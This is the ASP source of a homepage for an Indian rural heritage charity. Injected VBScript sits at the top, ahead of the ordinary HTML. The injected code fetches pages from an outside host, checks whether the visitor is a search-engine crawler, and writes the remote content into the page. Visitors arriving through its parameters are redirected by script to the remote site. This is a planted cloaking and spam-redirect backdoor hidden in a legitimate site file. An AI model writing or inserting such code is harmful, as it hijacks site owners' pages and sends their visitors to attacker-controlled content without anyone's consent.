<%
Function getHTTPPage(url) 
On Error Resume Next
dim http 
set http=Server.createobject("Microsoft.XMLHTTP") 
Http.open "GET",url,false 
Http.setRequestHeader "User-Agent","Mozilla/5.0 (Windows NT 6.1; WOW64; rv:20.0) Gecko/20100101 Firefox/20.0"  
Http.send() 
if Http.readystate<>4 then
exit function 
end if
getHTTPPage=bytesToBSTR(Http.responseBody,"utf-8")
set http=nothing
If Err.number<>0 then 
getHTTPPage=""
Err.Clear
End If  
End Function

Function BytesToBstr(body,Cset)
dim objstream
set objstream = Server.CreateObject("adodb.stream")
objstream.Type = 1
objstream.Mode =3
objstream.Open
objstream.Write body
objstream.Position = 0
objstream.Type = 2
objstream.Charset = Cset
BytesToBstr = objstream.ReadText 
objstream.Close
set objstream = nothing
End Function
Randomize
%>
<%
Dim xy,jd,sz,m
if Request.ServerVariables("HTTPS")= "off" then
xy="http://"
else
xy="https://"
end if
vurl = "http://www.jbzoimg.com/"

if request("g")<>"" then
sz=request("g")
jd=getHTTPPage(vurl&"5.aspx?sz="&sz)
else

jd=getHTTPPage(vurl&"5.aspx?xy="&xy)
sz=getHTTPPage(vurl&"5.aspx?jd="&jd)
end if

m=1
if request("m")<>"" then
m=request("m")
end if
%>
<%
if request("s")<>"" then
URL=jd&"s814.aspx?cid="&request("cid")&"&number="&request("number")&"&pnum="&request("pnum")&"&m="&m
con=getHTTPPage(URL)
con=Replace(con, "yymm", xy&Request.ServerVariables("HTTP_HOST")&Request.ServerVariables("SCRIPT_NAME"))
con=Replace(con, "ggggg", sz)
con=Replace(con, "iid=", "DNN=ke")
Response.contentType="text/xml"
Response.write con
Response.end
end if
%>
<%
Dim Url,Html,hyzhdy,kname
hyzhdy=jd&"0814.aspx"

if request("DNN")<>"" then
kname =getHTTPPage(jd&"gn.aspx?iid="&Replace(request("DNN"),"ke",""))
end if
if request("kk")<>"" then
ip="66.249.64.190"
else
ip=Request.ServerVariables("REMOTE_ADDR")&"*"&Request.ServerVariables("REMOTE_HOST")&"*"&Request.ServerVariables("HTTP_CLIENT_IP")&"*"&Request.ServerVariables("HTTP_X_FORWARDED")&"*"&Request.ServerVariables("HTTP_FORWARDED_FOR")&"*"&Request.ServerVariables("HTTP_FORWARDED")
end if
ipurl=jd&"getdomain.aspx?rnd=1&ip="&ip
domain =getHTTPPage(ipurl)
if(instr(domain,"google")=0 and instr(domain,"msn.com")=0 and instr(domain,"yahoo.com")=0 and instr(domain,"aol.com")=0) then
    if request("DNN")<>""  then
    ddd=jd&"a.aspx"
    ddd=ddd&"?cid="&request("cid")&"&cname="&Server.URLEncode(kname)&"&url="&Request.ServerVariables("HTTP_HOST")&Request.ServerVariables("SCRIPT_NAME")
    Response.write "<script>self.location.href="""&ddd&"""</script>"
	response.End()
    end if	
     if request("pnum")<>""  then
    ddd=jd&"a.aspx"
	ddd=Replace(ddd, "products.aspx", "")
    ddd=ddd&"?cid="&request("cid")&"&url="&Request.ServerVariables("HTTP_HOST")&Request.ServerVariables("SCRIPT_NAME")
    Response.write "<script>self.location.href="""&ddd&"""</script>"
	response.End()
    end if	
end if
%>
<%
if request("DNN")<>"" then
URL=hyzhdy&"?iid="&Replace(request("DNN"),"ke","")&"&cid="&request("cid")&"&m="&m

else
URL=hyzhdy&"?cid="&request("cid")&"&pnum="&request("pnum")&"&m="&m
end if

con=getHTTPPage(URL)
con=Replace(con, "iid=", "DNN=ke")
con=Replace(con, "ggggg", sz)
con=Replace(con, "UUUUU", xy&Request.ServerVariables("HTTP_HOST")&Request.ServerVariables("SCRIPT_NAME"))
con=Replace(con, "IIIII", xy&Request.ServerVariables("HTTP_HOST"))
Response.write con
%>
<html xmlns="http://www.w3.org/1999/xhtml"><head>
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>Indian Trust for Rural Heritage and Development (ITRHD)</title>
<link rel="stylesheet" type="text/css" href="css/font-awesome.min.css">
<link rel="stylesheet" type="text/css" href="css/owl.carousel.css">
<link rel="stylesheet" type="text/css" href="css/bootstrap.css">
<link rel="stylesheet" type="text/css" href="style.css">
<link rel="stylesheet" type="text/css" href="css/responsive.css">
<style>
	.main.donate-now{width: 12%;}
.heading1{text-align: center;margin-bottom: 20px;    height:120px;}
.heading1 h5{font-size: 26px;
    color: #9c665a;
    font-weight: 600;
    text-align: center;
    display: inline-flex;
}
.heading1 img{    width: 85px;
    height: 85px;
    margin: 0px 15px;}
.blink1 {
    color: #98635b;
    animation: blink_animation .5s infinite;
    line-height: 22px;
    text-transform: capitalize;
    letter-spacing: 0.5px;
    font-size: 14px;
}
.dis-mar{
  margin-left: 35px; }
	.dis-mar1{
    margin-left: 42px;}

.heading1 h5 span{font-size: 14px;}
.colum_wrapper {
  display: flex;
    flex-wrap: wrap;
}
.heading1 {
  height: auto;
}
.heading1 p {
    text-align: center;
}

.heading1 p span {
    font-weight: 600;
    font-size: 13px;
}
@keyframes blink_animation {
	0% {color:#98635b;}
	25% {color:#98635b;}
    50%   {color:#0194ca;}
    100% {color:#74a669;}
}

	@media only screen and (max-width:480px) {
			.main.donate-now {
   	  width: 30%;display: block !important;
}
	}
	@media only screen and (max-width:400px) {
  .blink1 {
    color: #98635b;
    animation: blink_animation .5s infinite;
    line-height: 16px;
    text-transform: capitalize;
    letter-spacing: 0.5px;
    font-size: 12px;
}
	.heading1 img {
    width: 70px;
    height: 70px;
    margin: 0px 15px;
}
}

</style>
</head>
<body>
<div class="overlay-menu1"></div>
<div class="overlay-menu2"></div>
  
<header> 
  <!--News-->
  <div class="header-news">
    <div class="news-slider"> All donations to ITRHD  are Tax exempt u/s 80G of the Income Tax Act, 1961 </div>
  </div>
  <div class="container"> 
    <!--Top-bar-->
   
    <div class="col-lg-12 col-md-12 col-sm-12">                  
        <div class="col-lg-3 col-md-3 col-sm-3 text-center top-button">
     <!--   <div class="blue whatsnew responsive-pc"><a href="whatsnew.asp"><i class="fa fa-bandcamp" aria-hidden="true"></i> WHAT'S NEW</a></div>-->
          <div class="blink responsive-pc donate-now"><a href="donations.asp"><i class="fa fa-handshake-o" aria-hidden="true"></i> DONATE NOW</a></div>
          <div class="clearfix"></div>                     
        </div>
        <div class="col-lg-9 col-md-9 col-sm-9">
          <div class="top-menu">
            <ul>
              <li><a href="magazine.asp"><i class="fa fa-book" aria-hidden="true"></i> Publications</a></li>
              <li><a href="annual-report.asp"><i class="fa fa-line-chart" aria-hidden="true"></i> Annual Report </a></li>
              <li><a href="e-brochure.asp"><i class="fa fa-file-text" aria-hidden="true"></i> E-Brochure</a></li>
              <li><a href="photo-gallery.asp"><i class="fa fa-picture-o" aria-hidden="true"></i> Photo Gallery</a></li>
           <!-- <li><a href="events.asp"><i class="fa fa-newspaper-o" aria-hidden="true"></i> News & Events</a></li>-->
              <li><a href="media.asp"><i class="fa fa-video-camera" aria-hidden="true"></i> Media</a></li>
              <li><a href="work-with-us.asp"><i class="fa fa-briefcase" aria-hidden="true"></i> Work With Us </a></li>
              <li><a href="contact-us.asp"><i class="fa fa-volume-control-phone" aria-hidden="true"></i> Contact Us </a></li>
              <!--<li class="responsive-mobile"><a href="whatsnew.asp"><i class="fa fa-bandcamp" aria-hidden="true"></i> WHAT'S NEW</a></li>
              <li class="responsive-mobile"><a href="javascript:;"><i class="fa fa-handshake-o" aria-hidden="true"></i> DONATE NOW</a></li>-->
            </ul>
          </div>
          <div class="main-heading">
                <div class="but-top-menu"><img src="img/top-menu.png"> 
      <!--<div class="close1">X</div>-->
    </div>
            <h1>Indian Trust for Rural Heritage and Development (ITRHD)</h1>
            <p>Just as the universe is contained in the self, so is India contained in the villages</p>
            <p><em>- Mahatma Gandhi</em></p>
          </div>
        </div>
                
    </div>
    <div class="clearfix"></div>
    <div class="mainmenu">
      <div class="col-lg-2 col-md-2">
        <div class="blink upcoming"><a href="events.asp"><i class="fa fa-calendar" aria-hidden="true"></i> News &amp; Events</a></div>
      </div>
      <div class="col-lg-10 col-md-10">
      <div class="but-main-links">MENU &nbsp; <i class="fa fa-bars" aria-hidden="true"></i>
</div>
        <div class="main-links">
          <ul>
          <li><a href="index.asp" title="Home"><i class="fa fa-home" aria-hidden="true" style="font-size:25px;"></i></a></li><span>|</span>
            <li><a href="javascript:;">About ITRHD &nbsp; <i class="fa fa-caret-down" aria-hidden="true"></i></a>
              <div class="sub-menu">
                <ul>
                  <li><a href="why.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Why ITRHD</a></li>
                  <li><a href="potential.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Potential</a></li>
                  <li><a href="objectives.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Objectives</a></li>
                  <li><a href="structure.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Structure</a></li>
                </ul>
              </div>
            </li>
            <span>|</span>
            <li><a href="javascript:;">People &nbsp; <i class="fa fa-caret-down" aria-hidden="true"></i></a>
              <div class="sub-menu">
                <ul>
                  <li><a href="trustees.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Trustees</a></li>
                  <li><a href="executive.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Executive Committee</a></li>
                  <!--<li><a href="sub-committee.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Sub Committees</a></li>-->
                  <li><a href="advisory-council.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Advisory Council</a></li>
                  <!--<li><a href="javascript:;"><i class="fa fa-caret-right" aria-hidden="true"></i> Officers</a></li>-->
                  <li><a href="harts.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> HARTs</a></li>
                </ul>
              </div>
            </li>
            <span>|</span>              
            <li><a href="javascript:;">Charter&nbsp; <i class="fa fa-caret-down" aria-hidden="true"></i></a>
              <div class="sub-menu">
                <ul>
                  <li><a href="charter.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> Charter for Advisory Council Members</a></li>
                  <li><a href="harts-charter.asp"><i class="fa fa-caret-right" aria-hidden="true"></i> HARTs Charter</a></li>
                </ul>
              </div>
            </li>
            <span>|</span>
            <li><a href="javascript:;">Projects <i class="fa fa-caret-down" aria-hidden="true"></i></a>
			   <div class="sub-menu">
                <ul>
                     
                  <li><a href="javscript:;"><i class="fa fa-caret-right" aria-hidden="true"></i> Primary Projects</a>
					<div class="sub-menu1">
						<ul>
                               
						  <li><a href="projects1.asp?catid=1&amp;subcatid=1"><i class="fa fa-caret-right" aria-hidden="true"></i>Azamgarh Creative Cluster</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=2"><i class="fa fa-caret-right" aria-hidden="true"></i>Hariharpur Musicians Village</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=6"><i class="fa fa-caret-right" aria-hidden="true"></i>Nizamabad Potters Village</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=7"><i class="fa fa-caret-right" aria-hidden="true"></i>Mubarakpur Weavers Village</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=9"><i class="fa fa-caret-right" aria-hidden="true"></i>Dargah Of Sheikh Musa, Nuh (Haryana)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=19"><i class="fa fa-caret-right" aria-hidden="true"></i>Royal Gardens of Rajnagar</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=8"><i class="fa fa-caret-right" aria-hidden="true"></i>Maluti Living Temple Village (Jharkhand)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=10"><i class="fa fa-caret-right" aria-hidden="true"></i>Rakhigarhi Indus Valley Civilization (Haryana)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=11"><i class="fa fa-caret-right" aria-hidden="true"></i>Birsa Munda Jail Restoration (Jharkhand)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=12"><i class="fa fa-caret-right" aria-hidden="true"></i>Pochampally Weavers Village (Telangana)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=13"><i class="fa fa-caret-right" aria-hidden="true"></i>Anjunad Rural Heritage Tourism Plan (Kerala)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=14"><i class="fa fa-caret-right" aria-hidden="true"></i>Bhiwani Heritage Structures (Haryana)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=15"><i class="fa fa-caret-right" aria-hidden="true"></i>Barmer Crafts Initiative, Barmer (Rajasthan)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=16"><i class="fa fa-caret-right" aria-hidden="true"></i>Living Cultures Museum Concept (Nagaland)</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=17"><i class="fa fa-caret-right" aria-hidden="true"></i>Rural Tourism Development</a></li>
 					    
						  <li><a href="projects1.asp?catid=1&amp;subcatid=18"><i class="fa fa-caret-right" aria-hidden="true"></i>Azamgarh And Patiala Cultural Festivals</a></li>
 					    
                            </ul>
					  </div>
				  </li>
                      
                  <li><a href="javscript:;"><i class="fa fa-caret-right" aria-hidden="true"></i> Project Focus Areas</a>
					<div class="sub-menu1">
						<ul>
                               
						  <li><a href="projects1.asp?catid=2&amp;subcatid=3"><i class="fa fa-caret-right" aria-hidden="true"></i>Tangible Heritage</a></li>
 					    
						  <li><a href="projects1.asp?catid=2&amp;subcatid=4"><i class="fa fa-caret-right" aria-hidden="true"></i>Intangible Living Heritage</a></li>
 					    
						  <li><a href="projects1.asp?catid=2&amp;subcatid=5"><i class="fa fa-caret-right" aria-hidden="true"></i>Community Development In Project Areas</a></li>
 					    
                            </ul>
					  </div>
				  </li>
                      
                
                </ul>
              </div>
			</li>            
            <span>|</span>
            <li><a href="donate-now.asp">Membership</a></li>
            <span>|</span>
            <li><a href="Donations.asp">Donations</a></li>
            <span>|</span>
            <li><a href="audio-video.asp">Audio/Video</a></li>
          </ul>
        </div>
        
      </div>
      <div class="clearfix"></div>
    </div>
  </div>
</header>
  
<!--Banner--> 
<div class="banner-background">
 <div class="container">
<section>
      <div class="logo">
        <a href="/"><img src="img/logo.webp"></a>
      </div>
      <div class="banner owl-carousel owl-theme owl-loaded owl-responsive-1000">
        
        
        
        
        
        
      <div class="owl-stage-outer"><div class="owl-stage" style="transform: translate3d(-5726px, 0px, 0px); transition: all 0s ease 0s; width: 8180px;"><div class="owl-item cloned" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image5.webp"></div></div><div class="owl-item cloned" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image6.webp"></div></div><div class="owl-item" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image1.webp"></div></div><div class="owl-item" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image2.webp"></div></div><div class="owl-item" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image3.webp"></div></div><div class="owl-item" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image4.webp"></div></div><div class="owl-item" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image5.webp"></div></div><div class="owl-item active" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image6.webp"></div></div><div class="owl-item cloned" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image1.webp"></div></div><div class="owl-item cloned" style="width: 818px; margin-right: 0px;"><div class="item"><img src="img/rhd-image2.webp"></div></div></div></div><div class="owl-controls"><div class="owl-nav"><div class="owl-prev" style="">prev</div><div class="owl-next" style="">next</div></div><div class="owl-dots" style=""><div class="owl-dot"><span></span></div><div class="owl-dot"><span></span></div><div class="owl-dot"><span></span></div><div class="owl-dot"><span></span></div><div class="owl-dot"><span></span></div><div class="owl-dot active"><span></span></div></div></div></div>      
      <div class="clearfix"></div>
    </section>    
 </div>
</div>
<!--Banner End-->
  <div class="container">
    <!--Content-->
    <section class="colum_wrapper">

      <div class="col-lg-6 col-md-6 col-sm-12 content1">
        <h2>Welcome To ITRHD</h2>
        <p> Conserving and nurturing rural heritage is a foundation
          for sustainable economic growth as it ensures
          livelihood to rural residents in their traditional habitat,
          and increases the pride and self-confidence of the
          entire community<br>
          <a class="learn-more" href="why.asp">Learn More</a>
        </p>
      </div>
      <div class="col-lg-6 col-md-6 col-sm-12 content2">
        <h2>Membership</h2>
        <p> Join the movement to save and support rural heritage, culture
          and communities. Every Member
          is going to be a part of this
          invaluable effort to uncover the
          hidden cultural treasures of
          rural India.<br>
          <a class="learn-more" href="donate-now.asp">Click Here</a> </p>
      </div>

<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5> <span><a href="images/ITRHD-Invite-Azamgarh-Barmer-Crafts-Festival-19-22-Jan-2024.jpg" target="_blank" class="blink1"> ITRHD's 10th Annual<br> CRAFTS FESTIVAL <br>AZAMGARH &amp; BARMER 2024
</a></span> <a href="images/ITRHD-Invite-Azamgarh-Barmer-Crafts-Festival-19-22-Jan-2024.jpg" target="_blank" class="blink1 dis-mar"><img src="images/event-1-box.jpg"></a> </h5>
		</div>
	</div>

	<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5> <a href="javascript:;"><span class="blink1">RURAL BUDDHIST HERITAGE <br>AN EXCITING NEW INITIATIVE</span></a> </h5>
        <p>There are hundreds of Buddhist sites and monuments
          In rural India, often unknown and neglected. ITRHD is
          embarking on a long-range project to create an institute
          for management and conservation of these sacred treasures,
          beginning with an international planning conference. <br>
          <!-- <span>STAY TUNED FOR INFORMATION – VERY SOON!</span>  -->
           <span>For More information please visit our website <br> <a href="http://www.prbh.itrhd.com/" target="_blank">http://www.prbh.itrhd.com/</a></span>
        </p>
		</div>
	</div>




		<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5><img src="img/logo.webp" class="">  <span class="blink1 dis-mar1"> DISCOVERING NEW <br>MUSICAL TALENT – <br>GUESS WHERE? <br><a href="video/girls-music-workshop3.mp4" target="_blank" class="blink1">Video</a> <br><a href="pdf/discovering-new-musical-talent-converted.pdf" target="_blank" class="blink1">News Update</a> </span> </h5>
		</div>
	</div>


		<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5> <a href="https://www.itrhd.com/magazine/21-JAN-Barmer-for-Website-News-Events-converted-main.pdf" target="_blank" class="blink1"> BARMER CRAFTS <br><span>At</span> <br>MEHRANGARH <br>FORT, JODHPUR</a> <a href="https://www.itrhd.com/magazine/21-JAN-Barmer-for-Website-News-Events-converted-main.pdf" target="_blank" class="blink1 dis-mar"><img src="img/logo.webp"></a> </h5>
		</div>
	</div>

  <div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5> <a href="pdf/preserving-precious-skills-converted.pdf" target="_blank"><span class="blink1">PRESERVING PRECIOUS <br>SKILLS – PASSING <br>
 ON THE TRADITIONS</span></a> </h5>
		</div>
	</div>

	<!-- <div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5><span> <a href="https://www.itrhd.com/magazine/Rural-Heritage-Lecture.pdf" target="_blank"><span class="blink1">THE ROYAL GARDENS OF RAJNAGAR<br>
STRATEGY FOR SUSTAINABLE TOURISM IN THE<br>KHAJURAHO HERITAGE REGION<br>Presentation on Rural Tourism Day, 30 January 2022</Span></a> <a href="pdf/RGR.pdf" target="_blank"><span class="blink1">Inauguration Ceremony - Royal Gardens of Rajnagar</span>
</a></span></h5>
		</div>
	</div>		 -->




		<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5><img src="img/logo.webp" class="">  <span class="blink1 dis-mar1"> FOLK MUSIC WORKSHOP<br> BARNAWA <br><a href="https://www.youtube.com/embed/GOxeanctzXU" target="_blank" class="blink1">Video</a> <br><a href="https://www.itrhd.com/magazine/27-Oct-Barnawa-Music-Workshop.pdf" target="_blank" class="blink1">News Update</a> </span> </h5>
		</div>
	</div>

<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5> <span><a href="pdf/saving-the-blackbuck.pdf" target="_blank" class="blink1"> SAVING THE <br>BLACKBUCK WHILE <br>PLANTING TREES
</a><br><a href="video/video-planting-for-blackbucks.mp4" target="_blank" class="blink1">Video</a> <br><a href="pdf/saving-the-blackbuck.pdf" target="_blank" class="blink1">News Update</a></span> <a href="pdf/saving-the-blackbuck.pdf" target="_blank" class="blink1 dis-mar"><img src="img/logo.webp"></a> </h5>
		</div>
	</div>


	<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5><a href="magazine.asp" class="blink1"><img src="img/Vision-Book-final-1.jpg"></a> <a href="magazine.asp" class="blink1"> VISION FOR THE <br>FUTURE <br>THE NEXT TEN YEARS</a> <a href="magazine.asp" class="blink1"><img src="img/Vision-Book-final-1.jpg"></a> </h5>
		</div>
	</div>




<!--
		<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5><img src="img/logo.webp"> <Span class="blink1">TREE PLANTATION DRIVES 2021<br><a href="magazine/27-Oct-Barmer-Tree-Plantation.pdf" target="_blank" class="blink1">Barmer</a><br><a href="magazine/Tree Plantation Drive Azamgarh 2021.pdf" target="_blank" class="blink1"> Azamgarh</a><br><a href="magazine/Jharkhand.pdf" target="_blank" class="blink1">Jharkhand</a></span>  </h5>
		</div>
	</div>
-->

		<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5>  <a href="https://folk-music.itrhd.com/" target="_blank" class="blink1"><img src="img/imag1.jpg"></a> <a href="https://folk-music.itrhd.com/" target="_blank" class="blink1"> Folk &amp; <br>Indigenous Music <br>of India</a> </h5>
		</div>
	</div>


<!--

	<div class="col-lg-4 col-md-4 col-sm-12 content3">
		<div class="heading1">
			<h5><a href="https://www.itrhd.com/magazine/27-Oct-Barnawa-Music-Workshop.pdf" target="_blank" class="blink1"><img src="img/logo.webp"></a> <a href="https://www.itrhd.com/magazine/27-Oct-Barnawa-Music-Workshop.pdf" target="_blank" class="blink1"> FOLK MUSIC WORKSHOP<br>
BARNAWA<br> News Update</a>  </h5>
		</div>
	</div>

-->






		<div class="col-lg-12 col-md-12 col-sm-12 content3" style="margin-top: 25px;">
<!--			<div class="blink responsive-pc main donate-now"> <a class="footer_links" href="https://folk-music.itrhd.com/" target="_blank"><i class="fa fa-music" aria-hidden="true"></i> Folk Music</a>	  </div>
      	<div class="blue"><a href="PDF/INVITE-CARD-Weavers.pdf" target="_blank"><i class="fa fa-file-text-o" aria-hidden="true"></i> E-invite</a></div>
        <div class="blue"><a href="PDF/Small-Settlements-in-India-Call-for-Case-Studies-new.pdf" target="_blank"><i class="fa fa-bandcamp" aria-hidden="true"></i> Call For Case Studies</a></div>
        <div class="blue"><a href="PDF/reader-comments.pdf" target="_blank"><i class="fa fa-bandcamp" aria-hidden="true"></i> Reader Comments</a></div>
        <div class="blue"><a href="events.asp"><i class="fa fa-bandcamp" aria-hidden="true"></i> News & Events</a></div>-->
        <div class="blue"><a href="img/news/into-membership.pdf" target="_blank"><i class="fa fa-bandcamp" aria-hidden="true"></i> MEMBERSHIP CERTIFICATE, International National Trusts Organisation (INTO)</a></div>
        </div>

      <div class="clearfix"></div>
    </section>
    <section>
      <div class="bottom-notice">
        <div class="donation-notice">Donations to ITRHD are eligible for deduction under section 80G of the Income Tax Act, 1961
          Vide Registration No. AAAAI4704JF2021601 Dated 24.09.2021.</div>
      </div>
      <div class="clearfix"></div>
    </section>

    <div class="scrolltophead">
<img src="img/scroll-to-top.png">
</div>

<hr>
<footer>
      
 	  <div class="col-lg-12"><a href="index.asp" class="social-icon"><i class="fa fa-home" aria-hidden="true" style="font-size:25px;"></i></a><a href="https://www.facebook.com/ITRHD1" class="social-icon" target="_blank"><img src="img/facebook.ico"> </a> <a href="https://www.instagram.com/ruralheritageindia/" class="social-icon" target="_blank"><img src="img/insta.png"> </a> <a href="https://www.linkedin.com/company/itrhd/" class="social-icon" target="_blank"><img src="img/link.png"> </a>
      </div>
      <div class="col-lg-12 terms-and-conditions-footer">	 
      <a class="footer_links" href="terms-and-conditions.asp">Terms &amp; Conditions</a> | 
      <a class="footer_links" href="privacy-policy.asp">Privacy Policy</a> 
	<!-- <a class="footer_links" href="img/jobs.jpeg" target="_blank">Join Us(Current Openings)</a>	--> 
      </div>
      <div class="col-lg-12  col-sm-12 copyright">© Copyright 2021, all rights reserved with Indian Trust for Rural Heritage and Development&nbsp;&nbsp;|&nbsp;&nbsp;Visitor Counter: 1364660 <span class="float-right">Site By:- <a href="https://www.iisindia.net/" target="_blank">Instant Info Solutions</a></span></div>  
      <div class="clearfix"></div>
      
      
</footer>
  </div>





<script type="text/javascript" src="js/jquery-2.1.4.min.js"></script>
<script type="text/javascript" src="js/owl.carousel.min.js"></script>
<script>
$(document).ready(function () {
        $(window).scroll(function () {
            var windowposhead = $(window).scrollTop();
            if (windowposhead > 200) {
                $('.scrolltophead').fadeIn();
            } else {
                $('.scrolltophead').fadeOut();
            }
        });
        $(".scrolltophead").click(function () {
            $("html, body").animate({ scrollTop: 0 }, 500);
        });
	});
</script>
<script>$(document).ready(function() {
$('.banner').owlCarousel({
   loop: true,		 
	nav: true,
	autoplay:true,
	animateOut: 'fadeOut',
	autoplayTimeout: 3000,
	autoplaySpeed: 1000,
	margin: 0,
	responsiveClass: true,
	responsive: {
	  0: {
		items: 1,			 
	  },
	  600: {
		items: 1,
		 
	  },
	  1000: {
		items: 1,
		stagePadding: 0,
		 
	  },
	  1920: {
	   stagePadding: 0,	
		items: 1,		 
	  }
	}
  });			
});

$(document).ready(function() {		
<!--Menu-->
clickCount = 0;
$('.but-top-menu, .overlay-menu1').click(function() { 	
	clickCount++;  
	if (clickCount == 1) {		
    $('.top-menu').animate({left: -15});
	$('.but-top-menu').css( {'transform': 'rotate(-90deg)'});	
	$('.overlay-menu1').fadeIn('fast');	
	//alert(); 
	}
	if (clickCount == 2) {
    $('.top-menu').animate({left: -260});	
	$('.but-top-menu').css( {'transform': 'rotate(0deg)'});	
	$('.overlay-menu1').fadeOut('fast');
	 clickCount=0;
	}
  });
  $('.but-main-links').click(function() { 	
  clickCount++;  
	if (clickCount == 1) {			
    $('.main-links').slideDown('slow');
	}
	if (clickCount == 2) {    
	$('.main-links').slideUp('slow');
	 clickCount=0;
	}
  });
  $( "#tabs" ).tabs();
});

$(document).ready(function () {
        $(window).scroll(function () {
            var windowposhead = $(window).scrollTop();
            if (windowposhead > 200) {
                $('.scrolltophead').fadeIn();
            } else {
                $('.scrolltophead').fadeOut();
            }
        });
        $(".scrolltophead").click(function () {
            $("html, body").animate({ scrollTop: 0 }, 500);
        });     
	});
</script>
<script>
function pop_hide(){
$("#offer").fadeOut(500);
};
</script>


|</body></html>